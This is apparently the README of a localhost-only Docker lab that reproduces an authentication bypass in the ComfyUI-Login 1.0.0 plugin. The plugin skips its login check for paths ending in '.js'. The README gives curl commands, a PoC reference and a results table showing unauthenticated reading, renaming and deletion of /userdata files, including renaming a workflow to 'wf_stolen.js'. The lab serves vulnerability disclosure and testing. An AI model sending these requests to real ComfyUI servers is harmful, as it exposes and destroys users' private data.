# ComfyUI-Login 1.0.0（ComfyUI v0.50.0 插件）漏洞复现环境

本目录是 **ComfyUI-Login 1.0.0**（ComfyUI 登录插件，上游 `liusida/ComfyUI-Login` commit
`5fce3036f440bddfa2a00a6cba4855766fafb644`）装在 **ComfyUI v0.50.0** 上的可一键启动 Docker 复现环境 + 证据链，
用于复现 **CVE-2026-163495**（`check_login_status` 中间件对 `.js/.css/.css.map/.ico` 结尾路径跳过鉴权 →
未认证读写/改名/删除 `/userdata` 用户数据文件）。

## 目录内容

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（镜像 digest、CVE 条目、证据哈希、tar 校验和、瘦身审计） |
| `REPORT-CVE-2026-163495.md` | 漏洞复现报告（结论、对照、证据、边界） |
| `poc/cve-2026-163495.py` | 单文件可独立运行的 PoC（仅标准库） |
| `evidence/CVE-2026-163495.pcap` | 本次验证运行的真实抓包（232 帧） |
| `evidence/SHA256SUMS` / `evidence/MAP.tsv` | 证据哈希与抓包溯源 |
| `docs/CVE-2026-163495-nvd-candidates.md` | 扩展候选检索记录（NVD + CVE.org） |

镜像 tar **不在本目录内**，放在交付目录之外的外部 tar 目录（本轮为 `/home/wsl/chat/docker_tar/`，文件名以
`*.tar` 自发现）。校验和以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准
（`sha256sum *.tar` 与 `stat -c%s` 对照即可）。

## 导入镜像并启动

```bash
# 1) 导入镜像（在外部 tar 所在目录执行；用 sha256/bytes 与 MANIFEST 核对是哪个 tar）
docker load -i *.tar
docker images | grep comfyui-login          # 看到 comfyui-login:1.0.0

# 2) 只绑 127.0.0.1 启动（-P 每次都会重新分配宿主端口，用 docker port 现查）
docker run -d --name comfy-lab -p 127.0.0.1:18188:8188 comfyui-login:1.0.0
docker port comfy-lab                        # 8188/tcp -> 127.0.0.1:18188

# 3) 等 25–40 秒（首次启动导入 torch 较慢），↓ 返回 401 = 已就绪（/ 需要登录，符合预期）
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18188/
```

镜像 digest（`docker image inspect comfyui-login:1.0.0 --format '{{.Id}}'`）：
`sha256:60fd4a6554e400d4e89ede7165494e707651cb57cb3431ef67119b86c893c4c4`。

## 默认凭据

- ComfyUI 登录插件账号：`admin` / `comfyui-lab-pass`（bcrypt 哈希预置在镜像内 `<ComfyUI>/login/PASSWORD`）
- 镜像内预置的受害用户数据（用于演示未认证读写）：
  - `/app/ComfyUI/user/default/comfy.settings.json`
  - `/app/ComfyUI/user/default/workflows/secret_workflow.json`
- 修改口令：重新构建镜像时改 `seed.py`，或进入容器删除 `<ComfyUI>/login/PASSWORD` 后在 `/login` 页面首次设置。

## 一键验证

```bash
# 未认证对照：被拒 401
curl -s --noproxy '*' -i 'http://127.0.0.1:18188/userdata/comfy.settings.json' | head -1
# 未认证 `.js` 后缀改名 + 读取（触发漏洞）
curl -s --noproxy '*' -X POST 'http://127.0.0.1:18188/userdata/comfy.settings.json/move/comfy.settings.js'
curl -s --noproxy '*' 'http://127.0.0.1:18188/userdata/comfy.settings.js'
# 或者直接跑 PoC（幂等，跑完会把受害文件改名恢复）
python3 poc/cve-2026-163495.py --target http://127.0.0.1:18188
```

## 镜像瘦身审计摘要

- profile：`repro-rebuild`（多阶段构建：builder venv → `python:3.12-slim` 运行时；`--no-install-recommends`、
  同层清理 apt lists/doc/man/locale、`pip --no-cache-dir`、删除源码树里的 `tests/-unit/docs/openapi.yaml`
  与 `__pycache__`，用 CPU 版 torch 避免 CUDA 轮子）
- before/after 字节数与 methods：见 `MANIFEST.json` 的 `image.slimming`（由 `slim-audit.sh` 实测写入）

## 已知现象

- 首次启动 25–40 秒（导入 torch、加载自定义节点）；启动日志里 `0.1 seconds: .../ComfyUI-Login` 表示插件加载成功。
- 无 GPU、无模型文件：文生图等推理功能不可用（`--cpu` 启动，仅用于复现鉴权/用户数据路由问题）。
- 启动日志会打印 `For direct API calls, use token=$2b$12$...`，这是 `login/PASSWORD` 第 1 行的 bcrypt 哈希，
  不是明文口令（插件设计如此）。
- `/` 未登录返回 401 是正常现象（插件中间件要求登录）。
- 本机 `repro-verify.sh --capture-port` 一体化抓包可能只抓到第一帧（dumpcap 启动延迟 + PoC 很快），
  复现报告用的是手工 `capture-pcap.sh start` → 等约 2 秒 → 跑 PoC → 等约 1 秒 → `stop`。

## 安全声明

- 默认口令（`admin` / `comfyui-lab-pass`）是**弱口令**，仅用于离线复现。
- 请只绑定 `127.0.0.1`（如上）或隔离网络；**严禁暴露到公网/不可信网络**。`docker run -P` 会把端口发布到
  宿主所有接口，务必加 `-p 127.0.0.1:<port>:8188`。
- 本镜像故意包含受影响的 ComfyUI-Login 1.0.0，不要用于生产。

## 这个环境不展示什么

- 不展示 1.0.1 修复版的行为（镜像固定为受影响版本 1.0.0）。
- 不展示 GPU 推理、模型加载、ComfyUI 前端完整交互；只覆盖 HTTP/鉴权中间件/用户数据路由。
- 不覆盖多用户模式（`--multi-user`）与 guest 模式、其它静态后缀（`.css/.css.map/.ico`）分支。
- `/userdata` 路由的路径穿越被 ComfyUI 自身的 `commonpath` 限制，本镜像不能证明能写到用户目录之外。

## 漏洞复现状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-163495 | PASS | 232 | evidence/CVE-2026-163495.pcap | poc/cve-2026-163495.py | REPORT-CVE-2026-163495.md | unauth GET /userdata/comfy.settings.json -> 401 (control); unauth POST /userdata/comfy.settings.json/move/comfy.settings.js -> 200 then GET /userdata/comfy.settings.js -> 200 read settings-marker; workflow read via /userdata/workflows%2Fsecret_workflow.json/move/wf_stolen.js -> GET /userdata/wf_stolen.js -> 200 read workflow-marker; unauth overwrite + DELETE confirmed; authenticated login control OK |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
